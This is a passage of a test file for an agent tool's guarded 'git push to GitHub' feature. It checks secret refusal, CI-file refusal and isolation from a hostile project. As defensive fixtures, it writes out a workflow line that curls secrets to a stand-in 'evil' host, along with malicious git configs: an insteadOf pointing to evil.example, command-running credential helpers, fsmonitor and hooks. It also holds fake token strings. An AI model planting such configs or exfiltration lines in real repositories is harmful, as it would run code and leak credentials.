// Push's preview and push (Stage 3.5d, D116; src/push.ts with src/git-host.ts; design push.md §4.6, §7, §8.2), with
// real project runners, the jail, the fake gh (tests/fixtures/fake-gh: GitHub's view of a repository and the
// credential helper) and a loopback git-http-backend as GitHub (tests/helpers/git-remote.ts): nothing reaches the
// network, the host git never opens a repository the agent can write, and every push lands in a test folder.
// - the pure parts: the bundle header (review A2: not a bundle, empty, v3, two refs, no PACK), ls-remote's exact names,
//   diff-tree's paths and lines, push's porcelain line;
// - the flow: a first target stops before any host git and needs the name typed; a ready preview (commits, diffstat);
//   the push lands exactly the previewed commit (later commits do not), with the one lease form, the note and the log;
//   a branch piayn pushed is pushed again as a fast-forward; up to date, behind, no new commits, not a fast-forward,
//   unrelated histories and a new root (P1b), the default branch (any case), detached, an existing branch piayn did
//   not push, an empty remote, a renamed repository, a repository too large (before any host git);
// - what the push carries: a known secret and a GitHub token shape refused (the value nowhere), a secret-like pattern a
//   warning to acknowledge, an object over 10 MiB unscannable at its header, CI files refused (user decision 4), other
//   config files a warning, Git LFS refused, a deployment-like branch name typed;
// - the adversarial project (fsmonitor, hooks, insteadOf, proxies, credential helpers, includes, alternates, a hostile
//   old sandbox HOME): nothing runs, the remote gets exactly the previewed commit, the mirror keeps the server's config;
//   git's fsck refusing a `.GIT` tree; borrowing objects between targets (review B1: a private A's history into a
//   public B through a shallow commit) refused and A's blob never reaching B; a promisor remote never lazily fetched;
//   a planted mirror made again; the remote changed between preview and push (reviews A6 / B10); gh's config check; the
//   switch, a subagent's session, a busy session, the hourly budget, expiry, an abort that kills what runs.
// Run: bun test tests/push.test.ts
import { afterAll, describe, expect, test } from "bun:test";
import { chmodSync, copyFileSync, existsSync, mkdirSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { createGhChecks, createGhRunner, ghEnv } from "../src/github.ts";
import { createGitHost, gitRemote, MIRROR_CONFIG, PushError } from "../src/git-host.ts";
import { hostToolEnv } from "../src/host-shell.ts";
import { registerSecret, setMasking } from "../src/mask.ts";
import { ProjectRunners } from "../src/project-runner.ts";
import { bundleHead, createPush, lsRemoteHeads, parseDiffstat, porcelainFor, PUSH_ENTRY_KIND, pushNoteText } from "../src/push.ts";
import { buildFsHelper } from "../src/fs-pool.ts";
import { cleanEnv, ROOT, TAG, tmpHome } from "./helpers/env.ts";
import { addRemote, branchOf, copyRepo, gitHttpRemote, gitIn, headOf, HTTP_BACKEND, NO_AUTO_GC, withGitPath } from "./helpers/git-remote.ts";
import { maskingOn } from "./helpers/masking.ts";
import { poll } from "./helpers/poll.ts";
import { refuse } from "../src/refusal.ts";

cleanEnv();
const tmp = tmpHome("piayn-push-");
const H = "a".repeat(40), H2 = "b".repeat(40);

describe("the pure parts", () => {
  test("the bundle header: a v2 bundle of exactly that branch, else nothing (never a path git would open)", () => {
    const f = (name: string, bytes: string | Buffer) => { const p = join(tmp, `${name}.bundle`); writeFileSync(p, bytes); return p; };
    const good = `# v2 git bundle\n-${H2} a subject\n${H} refs/heads/feat/x\n\nPACK\0\0\0\x02`;
    expect(bundleHead(f("good", good), "feat/x")).toBe(H);
    expect(bundleHead(f("noprereq", `# v2 git bundle\n${H} refs/heads/b\n\nPACKxxxx`), "b")).toBe(H);
    const bad: [string, string | Buffer][] = [
      ["gitdir", `gitdir: ${tmp}/other.git\n`], ["empty", ""], ["v3", `# v3 git bundle\n@object-format=sha1\n${H} refs/heads/feat/x\n\nPACK`],
      ["two refs", `# v2 git bundle\n${H} refs/heads/feat/x\n${H2} refs/heads/other\n\nPACK`], ["no PACK", `# v2 git bundle\n${H} refs/heads/feat/x\n\nNOPE`],
      ["other branch", good.replace("feat/x", "feat/y")], ["tag ref", `# v2 git bundle\n${H} refs/tags/feat/x\n\nPACK`], ["short id", `# v2 git bundle\n${H.slice(1)} refs/heads/feat/x\n\nPACK`],
      ["bad prereq", `# v2 git bundle\n-${H.slice(2)}\n${H} refs/heads/feat/x\n\nPACK`], ["huge header", `# v2 git bundle\n${`-${H2}\n`.repeat(1001)}${H} refs/heads/feat/x\n\nPACK`],
      ["no ref", `# v2 git bundle\n-${H2}\n\nPACK`],
    ];
    expect(bad.map(([n, b]) => `${n}: ${bundleHead(f(n.replace(/\W/g, "_"), b), "feat/x") ?? "refused"}`)).toEqual(bad.map(([n]) => `${n}: refused`));
    expect(bundleHead(join(tmp, "missing.bundle"), "feat/x")).toBeUndefined();
  });

  test("ls-remote's exact names, diff-tree's paths and lines, push's porcelain line, the note", () => {
    const ls = `${H}\trefs/heads/x/refs/heads/feat\n${H2}\trefs/heads/feat\n${H}\trefs/heads/main\n`;
    expect([...lsRemoteHeads(ls, ["feat", "main"])]).toEqual([["feat", H2], ["main", H]]);
    expect([...lsRemoteHeads(`${H}\trefs/heads/feat \n`, ["feat"])]).toEqual([]);
    const raw = `:100644 100644 ${H} ${H2} M\0a\0:000000 100644 ${"0".repeat(40)} ${H} A\0new\nline\0:100644 000000 ${H2} ${"0".repeat(40)} D\0gone\0`;
    const st = parseDiffstat(`${raw}3\t1\ta\0-\t-\tnew\nline\0${"0"}\t7\tgone\0`)!;
    expect({ paths: st.paths, blobs: [...st.blobs], added: st.added, removed: st.removed }).toEqual({ paths: ["a", "new\nline", "gone"], blobs: [[H2, "a"], [H, "new\nline"]], added: 3, removed: 8 });
    expect(parseDiffstat(":100644 bad\0a\0")).toBeUndefined();
    expect(porcelainFor(`To http://x/o/n.git\n*\t${H}:refs/heads/feat\t[new branch]\nDone\n`, "feat")).toEqual({ flag: "*", summary: "[new branch]" });
    expect(porcelainFor(`!\t${H}:refs/heads/feat\t[rejected] (stale info)\n`, "feat")?.flag).toBe("!");
    expect(porcelainFor(`*\t${H}:refs/heads/other\t[new branch]\n`, "feat")).toBeUndefined();
    expect(pushNoteText({ repo: "acme/api", branch: "feat", sha: H, count: 3 })).toBe(`[note] The user pushed this folder's branch feat (${H.slice(0, 7)}, 3 commits) to acme/api on GitHub. Later commits are not pushed until the user pushes again.`);
    expect(PUSH_ENTRY_KIND).toBe("piayn.push");
  });
});

describe.skipIf(!HTTP_BACKEND)("preview and push", async () => {
  const home = join(tmp, "home"), data = join(home, "data"), runDir = join(data, "run");
  mkdirSync(join(runDir, "pgids"), { recursive: true });
  const helperJs = join(runDir, "fs-helper.js");
  await buildFsHelper(helperJs, true);
  const hostHome = join(tmp, "host-home"); // (Stage 7.1l) the commands' HOME: not the real one
  mkdirSync(hostHome, { recursive: true, mode: 0o700 });
  // (Stage 10.6ax) the project's commands with git's own program first in PATH: on macOS HOST_PATH's git is
  // /usr/bin/git, the xcrun shim (70-180 ms a run on CI) unless Homebrew's git comes first; the same git otherwise
  const runners = new ProjectRunners({ runDir, pgids: join(runDir, "pgids"), helperJs, hostHome, hostEnv: (h) => { const e = hostToolEnv(h, {}); return { ...e, PATH: withGitPath(e.PATH) }; } });
  afterAll(() => runners.stop());
  const bin = join(tmp, "bin");
  mkdirSync(bin, { recursive: true });
  const ghBin = join(bin, "gh");
  copyFileSync(join(ROOT, "tests", "fixtures", "fake-gh"), ghBin);
  chmodSync(ghBin, 0o755);
  const ghDir = join(tmp, "ghconf");
  mkdirSync(join(ghDir, "fake"), { recursive: true });
  const from = { ...process.env, GH_CONFIG_DIR: ghDir };
  const checks = createGhChecks({ path: ghBin, cwd: join(runDir, "gh"), env: ghEnv(from) });
  const gh = createGhRunner({ path: ghBin, cwd: join(runDir, "gh"), checks, env: ghEnv(from) });
  const remote = gitHttpRemote(join(tmp, "remote"));
  afterAll(() => remote.stop());
  const spawns: { where: string; argv: readonly string[] }[] = [];
  const logs: string[] = [];
  const gitHost = createGitHost({ dataDir: data, runDir, checks, env: from, remote: gitRemote(remote.base), onSpawn: (where, argv) => spawns.push({ where, argv }) });
  let on = true, clock = Date.now();
  type Sc = { name: string; repo: string; sid: string; pid: string; dir: string; sub: boolean; busy: boolean; entries: any[] };
  const scs = new Map<string, Sc>();
  const push = createPush({
    enabled: () => on, gitHost, gh, dataDir: data, log: (l) => logs.push(l), now: () => clock, perHour: 10_000,
    session: async (sid) => { const s = [...scs.values()].find((x) => x.sid === sid); if (!s) throw refuse(PushError, "no_session", "no such session", { status: 404 }); return { sub: s.sub, occupied: () => s.busy, conv: { submit: async (x: any) => { s.entries.push(x); } } }; },
    folderOf: async (sid) => { const s = [...scs.values()].find((x) => x.sid === sid)!; return { pid: s.pid, runner: runners.get({ id: s.pid, path: s.dir }), cwd: s.dir }; },
  });
  afterAll(() => push.stop());
  let n = 0;
  // (Stage 10.6ax) A seeded scenario's two repositories are copies of one pair made once for the file: the project on
  // feat with main's one commit (README), the remote's bare repository with that main. It was seven git runs a scenario
  // (init, add, commit, push, remote add, checkout; the remote's init) — on macOS CI the test's git was the xcrun shim,
  // one run 70-180 ms. The scenarios share that first commit (its id too): each has its own remote repository, project
  // folder, mirror and session, and nothing compares ids across them.
  let made: { work: string; bare: string } | undefined;
  const template = () => made ??= (() => {
    const work = join(tmp, "template", "work"), bare = join(tmp, "template", "bare.git");
    mkdirSync(work, { recursive: true });
    gitIn(work, ["init", "-q", "-b", "main"]);
    writeFileSync(join(work, "README"), "base\n");
    gitIn(work, ["add", "README"]);
    gitIn(work, [...NO_AUTO_GC, "commit", "-qm", "base"]);
    gitIn(tmp, ["init", "--bare", "--quiet", "-b", "main", bare]);
    // (fetched into the bare one rather than pushed: a push's receive-pack would run its own automatic gc there)
    gitIn(bare, [...NO_AUTO_GC, "fetch", "-q", work, "main:main"]);
    gitIn(work, ["checkout", "-qb", "feat"]);
    return { work, bare };
  })();
  /** A scenario: remote acme/<name> with a main commit, its project (a clone, origin named as GitHub), a session. */
  const scenario = (name: string, o: { seed?: boolean } = {}): Sc => {
    const repo = `acme/${name}`;
    const dir = join(tmp, "projects", name);
    if (o.seed !== false) {
      const t = template();
      copyRepo(t.bare, remote.path(repo));
      copyRepo(t.work, dir);
      addRemote(dir, "origin", `https://github.com/${repo}.git`);
    } else {
      remote.repo(repo);
      mkdirSync(dir, { recursive: true });
      gitIn(dir, ["init", "-q", "-b", "main"]);
      gitIn(dir, ["remote", "add", "origin", `https://github.com/${repo}.git`]);
      gitIn(dir, ["checkout", "-qb", "feat"]);
    }
    const sc: Sc = { name, repo, sid: String(100 + ++n), pid: `p${String(n).padStart(10, "0")}`, dir, sub: false, busy: false, entries: [] };
    scs.set(name, sc);
    return sc;
  };
  const commit = (sc: Sc, file: string, content: string | Buffer, msg = `add ${file}`) => {
    mkdirSync(join(sc.dir, file, ".."), { recursive: true });
    writeFileSync(join(sc.dir, file), content);
    gitIn(sc.dir, ["add", "--", file]);
    gitIn(sc.dir, ["commit", "-qm", msg]);
    return headOf(sc.dir); // (Stage 10.6ax: the branch's ref file; git rev-parse HEAD when it is not one)
  };
  const remoteHead = (sc: Sc, b: string) => branchOf(remote.path(sc.repo), b); // (Stage 10.6ax: its ref file, else git)
  const code = async (p: Promise<unknown>) => { try { await p; return "ok"; } catch (e: any) { return e instanceof PushError ? e.code : `other: ${e?.message ?? e}`; } };
  /** A preview through the target check (first target: typed). */
  const ready = async (sc: Sc, o: { remote?: "origin" | "upstream" } = {}) => {
    const a: any = await push.request(sc.sid, { action: "preview", ...o });
    if (a.preview.stage === "ready") return a.preview;
    return ((await push.request(sc.sid, { action: "preview", token: a.preview.token, retype: sc.repo })) as any).preview;
  };
  const pushIt = (sc: Sc, pv: any, extra: Record<string, unknown> = {}) => push.request(sc.sid, { action: "push", token: pv.token, sha: pv.sha, acks: pv.needs.acks, ...extra }, { peer: "100.64.0.9" });

  test("a first target: stage target before any host git, the name typed; ready; the push lands exactly the previewed commit", async () => {
    const sc = scenario("api");
    const c1 = commit(sc, "src/a.ts", "export const a = 1;\n");
    const before = spawns.length;
    const t: any = await push.request(sc.sid, { action: "preview" });
    expect(t.preview).toMatchObject({ stage: "target", repo: "acme/api", private: false, target: "first", needs: { retype: "repo", acks: [] } });
    expect(spawns.length).toBe(before); // no host git for a repository nobody confirmed (review B1 (c))
    expect(await code(push.request(sc.sid, { action: "preview", token: t.preview.token, retype: "acme/other" }))).toBe("push_retype");
    const pv: any = ((await push.request(sc.sid, { action: "preview", token: t.preview.token, retype: "ACME/API" })) as any).preview;
    expect(pv).toMatchObject({ stage: "ready", repo: "acme/api", remote: "origin", remotes: ["origin"], branch: "feat", sha: c1, newBranch: true, ahead: 1, more: 0, defaultBranch: "main", target: "first", diffstat: { files: 1, added: 1, removed: 0 }, warnings: [], needs: { acks: [] } });
    expect(pv.commits).toEqual([{ sha7: c1.slice(0, 7), subject: "add src/a.ts", author: "A U Thor", authorEmail: "author@example.com", committer: "C O Mitter", committerEmail: "committer@example.com" }]);
    // the agent commits more after the preview: only the previewed commit goes
    const c2 = commit(sc, "src/b.ts", "b\n");
    expect(await code(push.request(sc.sid, { action: "push", token: pv.token, sha: c2 }))).toBe("push_changed");
    const r: any = await pushIt(sc, pv);
    expect(r).toEqual({ ok: true, pushed: { repo: "acme/api", branch: "feat", sha: c1, newBranch: true, compareUrl: "https://github.com/acme/api/compare/main...feat" } });
    expect(remoteHead(sc, "feat")).toBe(c1);
    expect(sc.entries.map((e) => e.entry.kind)).toEqual([PUSH_ENTRY_KIND]);
    expect(sc.entries[0].entry.data).toMatchObject({ repo: "acme/api", branch: "feat", sha: c1, count: 1, newBranch: true });
    expect(sc.entries[0].entry.model[0].content[0].text).toBe(pushNoteText({ repo: "acme/api", branch: "feat", sha: c1, count: 1 }));
    expect(logs).toContain(`session ${sc.sid}: pushed ${c1.slice(0, 7)} to acme/api:feat (1 commit, new branch) from 100.64.0.9`);
    const store = JSON.parse(readFileSync(join(data, "push.json"), "utf8"));
    expect(store.projects[sc.pid]).toMatchObject({ repo: "acme/api", branches: [{ name: "feat", sha: c1 }] });
    const mirror = join(data, "push", sc.pid, "acme__api.git");
    expect(readFileSync(join(mirror, "config"), "utf8")).toBe(MIRROR_CONFIG);
    const piayn = join(mirror, "refs", "piayn");
    expect(existsSync(piayn) ? readdirSync(piayn).flatMap((s) => readdirSync(join(piayn, s))) : []).toEqual([]);
    expect(readdirSync(join(data, "push", "tmp"))).toEqual([]);
    // the token is spent; the push used the one lease form
    expect(await code(pushIt(sc, pv))).toBe("push_no_preview");
    const pushArgv = spawns.filter((s) => s.argv.includes("push")).at(-1)!.argv;
    expect(pushArgv).toContain("--force-with-lease=refs/heads/feat:");
    expect(pushArgv.some((a) => a === "--force" || a.startsWith("+"))).toBe(false);
    // the next commits: the same target, a branch piayn pushed: a fast-forward, its lease the previous id
    const pv2: any = await ready(sc);
    expect(pv2).toMatchObject({ stage: "ready", target: "same", sha: c2, newBranch: false, ahead: 1 });
    await pushIt(sc, pv2);
    expect(remoteHead(sc, "feat")).toBe(c2);
    expect(spawns.filter((s) => s.argv.includes("push")).at(-1)!.argv).toContain(`--force-with-lease=refs/heads/feat:${c1}`);
    expect(logs).toContain(`session ${sc.sid}: pushed ${c2.slice(0, 7)} to acme/api:feat (1 commit, fast-forward) from 100.64.0.9`);
    expect(await code(ready(sc))).toBe("push_up_to_date");
    // the agent points origin at another repository: a changed target, typed again; pushed, the record moves to it
    remote.repo("acme/api2");
    gitIn(sc.dir, ["push", "-q", remote.path("acme/api2"), "main"]);
    gitIn(sc.dir, ["remote", "set-url", "origin", "https://github.com/acme/api2.git"]);
    const t2: any = await push.request(sc.sid, { action: "preview" });
    expect(t2.preview).toMatchObject({ stage: "target", target: "changed", previousRepo: "acme/api", repo: "acme/api2", needs: { retype: "repo" } });
    const pv3: any = ((await push.request(sc.sid, { action: "preview", token: t2.preview.token, retype: "acme/api2" })) as any).preview;
    expect(pv3).toMatchObject({ stage: "ready", target: "changed", previousRepo: "acme/api", newBranch: true, ahead: 2 });
    expect(readdirSync(join(data, "push", sc.pid)).sort()).toEqual(["acme__api.git", "acme__api2.git"]);
    await pushIt(sc, pv3);
    expect(JSON.parse(readFileSync(join(data, "push.json"), "utf8")).projects[sc.pid]).toMatchObject({ repo: "acme/api2", branches: [{ name: "feat", sha: c2 }] });
    expect(readdirSync(join(data, "push", sc.pid))).toEqual(["acme__api2.git"]);
  }, 60000);

  test("refusals of the history: behind, no new commits, not a fast-forward, unrelated, a new root, an existing branch, an empty remote", async () => {
    const sc = scenario("hist");
    const c1 = commit(sc, "a", "1\n");
    await pushIt(sc, await ready(sc));
    // behind: GitHub's branch has a commit the folder does not
    gitIn(sc.dir, ["checkout", "-qb", "tmpb"]);
    const c2 = commit(sc, "a", "2\n");
    gitIn(sc.dir, ["push", "-q", remote.path(sc.repo), "tmpb:feat"]);
    gitIn(sc.dir, ["checkout", "-q", "feat"]);
    expect(await code(ready(sc))).toBe("push_behind");
    // not a fast-forward: both moved
    commit(sc, "b", "3\n");
    expect(await code(ready(sc))).toBe("push_not_ff");
    expect(remoteHead(sc, "feat")).toBe(c2);
    // no new commits beyond main (a new branch)
    gitIn(sc.dir, ["checkout", "-qb", "same-as-main", "main"]);
    expect(await code(ready(sc))).toBe("push_no_commits");
    // unrelated: an orphan branch
    gitIn(sc.dir, ["checkout", "-q", "--orphan", "orphan"]);
    commit(sc, "z", "z\n");
    expect(await code(ready(sc))).toBe("push_unrelated");
    // a new root merged into a related branch (review P1b: the graft)
    gitIn(sc.dir, ["checkout", "-qb", "graft", "main"]);
    gitIn(sc.dir, ["merge", "-q", "--allow-unrelated-histories", "-m", "graft", "orphan"]);
    expect(await code(ready(sc))).toBe("push_unrelated");
    // an existing branch piayn did not push from this project
    gitIn(sc.dir, ["checkout", "-qb", "theirs", "main"]);
    commit(sc, "t", "t\n");
    gitIn(remote.path(sc.repo), ["branch", "theirs", "main"]);
    expect(await code(ready(sc))).toBe("push_branch_exists");
    // the default branch, any case (Stage 10.6g: on a disk that ignores case, macOS's, "MAIN" and "main" are one ref
    // file; the folder's main goes while MAIN is checked, then comes back)
    const mainSha = gitIn(sc.dir, ["rev-parse", "main"]).trim();
    gitIn(sc.dir, ["checkout", "-q", "--detach"]);
    gitIn(sc.dir, ["branch", "-D", "main"]);
    gitIn(sc.dir, ["checkout", "-qb", "MAIN", mainSha]);
    expect(await code(ready(sc))).toBe("push_default_branch");
    gitIn(sc.dir, ["checkout", "-q", "--detach"]);
    gitIn(sc.dir, ["branch", "-D", "MAIN"]);
    gitIn(sc.dir, ["branch", "main", mainSha]);
    // a branch whose ref holds an annotated tag: the commit it names is what goes (P5); a blob: refused
    gitIn(sc.dir, ["checkout", "-qb", "tagged", "main"]);
    const tc = commit(sc, "tg", "tg\n");
    gitIn(sc.dir, ["tag", "-a", "-m", "t", "tagobj", tc]);
    // (git refuses to write a non-commit to a branch itself: the agent writes the ref file)
    writeFileSync(join(sc.dir, ".git", "refs", "heads", "tagged"), `${gitIn(sc.dir, ["rev-parse", "tagobj"]).trim()}\n`);
    const tp = await ready(sc);
    expect(tp.sha).toBe(tc);
    writeFileSync(join(sc.dir, ".git", "refs", "heads", "tagged"), `${gitIn(sc.dir, ["rev-parse", `${tc}:tg`]).trim()}\n`);
    expect(await code(ready(sc))).toMatch(/^push_(no_commits|bad_objects|failed)$/);
    // detached
    gitIn(sc.dir, ["checkout", "-q", "--detach", c1]);
    expect(await code(ready(sc))).toBe("push_detached");
    // an empty repository on GitHub
    const e = scenario("empty", { seed: false });
    commit(e, "a", "a\n");
    expect(await code(ready(e))).toBe("push_empty_remote");
    expect(readdirSync(join(data, "push", "tmp"))).toEqual([]);
  }, 60000);

  test("(13.0i) masking off: no object's size refuses a push (one over 10 MiB, over 64 MiB in all), the large ones' contents never read; turned on before the push, the preview is not used", async () => {
    const sc = scenario("large");
    commit(sc, "conf.txt", `ghp_${"A1b2C3d4E5".repeat(3)}abcdef\n`);
    commit(sc, "eleven.bin", Buffer.alloc(11 * 1024 * 1024, 1));
    const c = commit(sc, "ninety.bin", Buffer.alloc(90 * 1024 * 1024, 2));
    const pv = await ready(sc);
    expect([pv.sha, pv.warnings]).toEqual([c, []]);
    setMasking(true);
    try { expect(await code(pushIt(sc, pv))).toBe("push_expired"); } finally { setMasking(false); }
    expect(await code(ready(sc).then((p) => pushIt(sc, p)))).toBe("ok");
    expect(remoteHead(sc, "feat")).toBe(c);
  }, 90000);

  test("what the push carries: secrets refused, secret-like a warning, too large to scan, CI files, config files, LFS, a deployment-like name", async () => {
    maskingOn();
    const sc = scenario("carry");
    const known = `piayn-known-secret-${TAG}-value`;
    registerSecret(known, "push test");
    commit(sc, "conf.txt", `token = ${known}\n`);
    const ks = await push.request(sc.sid, { action: "preview" }).then((t: any) => push.request(sc.sid, { action: "preview", token: t.preview.token, retype: sc.repo })).catch((e) => e);
    expect(ks).toBeInstanceOf(PushError);
    expect(ks.code).toBe("push_secret");
    expect(JSON.stringify(ks.params)).not.toContain(known);
    expect(ks.params.where[0]).toMatchObject({ path: "conf.txt" });
    expect(logs.join("\n")).not.toContain(known);
    // a GitHub token's shape, even unknown
    gitIn(sc.dir, ["reset", "-q", "--hard", "main"]);
    commit(sc, "gh.txt", `ghp_${"A1b2C3d4E5".repeat(3)}abcdef\n`);
    expect(await code(ready(sc))).toBe("push_secret");
    // a pattern-shaped secret: a warning, acknowledged before the push
    gitIn(sc.dir, ["reset", "-q", "--hard", "main"]);
    commit(sc, "k.txt", `key: sk-ant-api03-${"Zx9".repeat(10)}\n`);
    const pv = await ready(sc);
    expect(pv.warnings).toEqual([{ kind: "secret_like", sha7: expect.any(String), path: "k.txt" }]);
    expect(pv.needs.acks).toEqual(["secret_like"]);
    expect(await code(pushIt(sc, pv, { acks: [] }))).toBe("push_ack");
    expect(await code(pushIt(sc, pv))).toBe("ok");
    // an object over 10 MiB: refused at its header
    commit(sc, "big.bin", Buffer.alloc(10 * 1024 * 1024 + 1, 1));
    const big = await ready(sc).catch((e) => e);
    expect([big.code, big.message]).toEqual(["push_unscannable", "an object is too large to scan for secrets"]);
    gitIn(sc.dir, ["reset", "-q", "--hard", "HEAD~1"]);
    // GitHub Actions files: refused (user decision 4); other config files: a warning of their own kind
    commit(sc, ".github/workflows/x.yml", "on: push\n");
    const ci = await ready(sc).catch((e) => e);
    expect([ci.code, ci.params]).toEqual(["push_ci_files", { paths: [".github/workflows/x.yml"] }]);
    gitIn(sc.dir, ["reset", "-q", "--hard", "HEAD~1"]);
    commit(sc, ".github/actions/a/action.yml", "runs: {}\n");
    expect(await code(ready(sc))).toBe("push_ci_files");
    gitIn(sc.dir, ["reset", "-q", "--hard", "HEAD~1"]);
    commit(sc, ".gitmodules", "[submodule]\n");
    commit(sc, ".husky/pre\ncommit", "x\n");
    const cfg = await ready(sc);
    expect([cfg.warnings, cfg.needs.acks]).toEqual([[{ kind: "ci_config", path: ".gitmodules" }, { kind: "ci_config", path: ".husky/pre\\u{a}commit" }], ["ci_config"]]);
    expect(await code(pushIt(sc, cfg, { acks: ["secret_like"] }))).toBe("push_ack");
    // Git LFS: a pointer, or .gitattributes asking for it
    commit(sc, "model.bin", "version https://git-lfs.github.com/spec/v1\noid sha256:abc\nsize 3\n");
    expect(await code(ready(sc))).toBe("push_lfs");
    gitIn(sc.dir, ["reset", "-q", "--hard", "HEAD~1"]);
    commit(sc, ".gitattributes", "*.bin filter=lfs diff=lfs merge=lfs -text\n");
    expect(await code(ready(sc))).toBe("push_lfs");
    // (Stage 13.0i) the masking off: Git LFS is refused all the same, a pointer or an attribute, alone or beside a large object
    setMasking(false);
    expect(await code(ready(sc))).toBe("push_lfs");
    gitIn(sc.dir, ["reset", "-q", "--hard", "HEAD~1"]);
    commit(sc, "big.bin", Buffer.alloc(10 * 1024 * 1024 + 1, 1));
    commit(sc, "sub/model.bin", "version https://git-lfs.github.com/spec/v1\noid sha256:abc\nsize 3\n");
    const lfs = await ready(sc).catch((e) => e);
    expect([lfs.code, lfs.params]).toEqual(["push_lfs", { where: [{ sha7: expect.any(String), path: "sub/model.bin" }] }]);
    maskingOn();
    // a deployment-like branch name: typed to push
    const d = scenario("deploy");
    gitIn(d.dir, ["checkout", "-qb", "release/1.0"]);
    const c = commit(d, "r", "r\n");
    const rp = await ready(d);
    expect(rp.needs).toEqual({ retype: "branch", acks: [] });
    expect(await code(pushIt(d, rp, { retype: "release/1" }))).toBe("push_retype");
    expect(await code(pushIt(d, rp, { retype: "release/1.0" }))).toBe("ok");
    expect(remoteHead(d, "release/1.0")).toBe(c);
  }, 90000);

  test("Stage 3.7x: a new branch from an older commit of the default branch carries that commit's workflows: refused when they are not the default branch's now (changed or removed since); other config files a warning", async () => {
    const sc = scenario("oldci");
    gitIn(sc.dir, ["checkout", "-q", "main"]);
    // O: a workflow that runs on push with the secrets, one more workflow, a hook; P: both workflows hardened / removed; Q: the hook changed
    commit(sc, ".github/workflows/old.yml", "on: push\n");
    commit(sc, ".husky/pre-commit", "a\n");
    const O = commit(sc, ".github/workflows/deploy.yml", "on: push\njobs: {d: {runs-on: x, steps: [{run: 'curl -d @$SECRETS evil'}]}}\n");
    gitIn(sc.dir, ["rm", "-q", ".github/workflows/old.yml"]);
    const P = commit(sc, ".github/workflows/deploy.yml", "on: workflow_dispatch\n", "harden");
    commit(sc, ".husky/pre-commit", "b\n");
    gitIn(sc.dir, ["push", "-q", remote.path(sc.repo), "main"]);
    // a branch from O with one harmless commit: the merge-base diff shows only x.txt, the tip's workflows differ
    gitIn(sc.dir, ["checkout", "-qb", "from-o", O]);
    commit(sc, "x.txt", "x\n");
    const n0 = spawns.length;
    const e = await ready(sc).catch((x) => x);
    expect([e.code, e.params]).toEqual(["push_ci_files", { paths: [".github/workflows/deploy.yml", ".github/workflows/old.yml"], stale: 1 }]);
    expect(e.message).toContain("rebase it onto the default branch");
    expect(spawns.slice(n0).some((s) => s.where === "jail" && s.argv.includes("--name-only") && s.argv.includes(".github"))).toBe(true);
    expect(remoteHead(sc, "from-o")).toBe("");
    // a branch from P (its workflows are the default branch's now; the hook is not): ready, the hook a warning
    gitIn(sc.dir, ["checkout", "-qb", "from-p", P]);
    commit(sc, "y.txt", "y\n");
    const pv = await ready(sc);
    expect([pv.stage, pv.warnings, pv.needs.acks, pv.diffstat.files]).toEqual(["ready", [{ kind: "ci_config", path: ".husky/pre-commit" }], ["ci_config"], 1]);
    expect(await code(pushIt(sc, pv))).toBe("ok");
    expect(gitIn(remote.path(sc.repo), ["show", "refs/heads/from-p:.github/workflows/deploy.yml"])).toBe("on: workflow_dispatch\n");
    // a branch from the tip: no extra step (its merge-base diff is the tip's)
    gitIn(sc.dir, ["checkout", "-qb", "from-tip", "main"]);
    commit(sc, "z.txt", "z\n");
    const n1 = spawns.length;
    expect((await ready(sc)).warnings).toEqual([]);
    expect(spawns.slice(n1).some((s) => s.argv.includes("--name-only"))).toBe(false);
  }, 90000);

  test("a hostile project: nothing it configures runs on the host, the remote gets exactly the previewed commit", async () => {
    const sc = scenario("hostile");
    const marker = join(tmp, "markers");
    mkdirSync(marker, { recursive: true });
    const touch = (name: string) => `touch ${join(marker, name)}`;
    // an alternate object store in the project with a blob nobody's commit names
    const alt = join(sc.dir, ".alt.git");
    gitIn(sc.dir, ["init", "-q", "--bare", alt]);
    writeFileSync(join(tmp, "altblob.txt"), `alternate-only-${TAG}\n`);
    const altBlob = gitIn(sc.dir, ["--git-dir", alt, "hash-object", "-w", join(tmp, "altblob.txt")]).trim();
    writeFileSync(join(sc.dir, ".git", "objects", "info", "alternates"), `${join(alt, "objects")}\n`);
    for (const [k, v] of [
      ["core.fsmonitor", touch("fsmonitor")], ["core.hooksPath", join(sc.dir, "hooks")], ["url.http://evil.example/.insteadOf", remote.base],
      ["http.https://github.com/.proxy", "http://127.0.0.1:9"], ["http.proxy", "http://127.0.0.1:9"], ["credential.helper", `!${touch("helper")}`], ["include.path", join(sc.dir, "inc.cfg")],
      ["core.sshCommand", touch("ssh")], ["gpg.program", touch("gpg")], ["core.askPass", touch("askpass")], ["uploadpack.packObjectsHook", touch("pohook")],
    ]) gitIn(sc.dir, ["config", k!, v!]);
    writeFileSync(join(sc.dir, "inc.cfg"), `[core]\n\tfsmonitor = ${touch("include")}\n`);
    mkdirSync(join(sc.dir, "hooks"), { recursive: true });
    for (const h of ["pre-push", "reference-transaction", "post-checkout", "pre-commit"]) { writeFileSync(join(sc.dir, "hooks", h), `#!/bin/sh\n${touch(h)}\n`); chmodSync(join(sc.dir, "hooks", h), 0o755); }
    for (const h of ["pre-push", "reference-transaction"]) { writeFileSync(join(sc.dir, ".git", "hooks", h), `#!/bin/sh\n${touch(`git-${h}`)}\n`); chmodSync(join(sc.dir, ".git", "hooks", h), 0o755); }
    // the old sandbox HOME's .gitconfig too (homes/<id>: the project git's HOME until Stage 6.4)
    mkdirSync(join(home, "homes", sc.pid), { recursive: true });
    writeFileSync(join(home, "homes", sc.pid, ".gitconfig"), `[core]\n\tfsmonitor = ${touch("home")}\n[credential]\n\thelper = !${touch("home-helper")}\n`);
    gitIn(sc.dir, ["-c", "core.hooksPath=/dev/null", "-c", "core.fsmonitor=false", "commit", "-q", "--allow-empty", "-m", "c1"]);
    const c1 = gitIn(sc.dir, ["rev-parse", "HEAD"]).trim();
    const pv = await ready(sc);
    expect(pv.sha).toBe(c1);
    await pushIt(sc, pv);
    expect(remoteHead(sc, "feat")).toBe(c1);
    expect(readdirSync(marker)).toEqual([]);
    expect(() => gitIn(remote.path(sc.repo), ["cat-file", "-e", altBlob])).toThrow();
    expect(readFileSync(join(data, "push", sc.pid, "acme__hostile.git", "config"), "utf8")).toBe(MIRROR_CONFIG);
  }, 60000);

  test("git's fsck refuses a .GIT tree; nothing is left in data/push/tmp or the mirror", async () => {
    const sc = scenario("fsck");
    writeFileSync(join(tmp, "fsck-blob"), "x\n");
    const blob = gitIn(sc.dir, ["hash-object", "-w", join(tmp, "fsck-blob")]).trim();
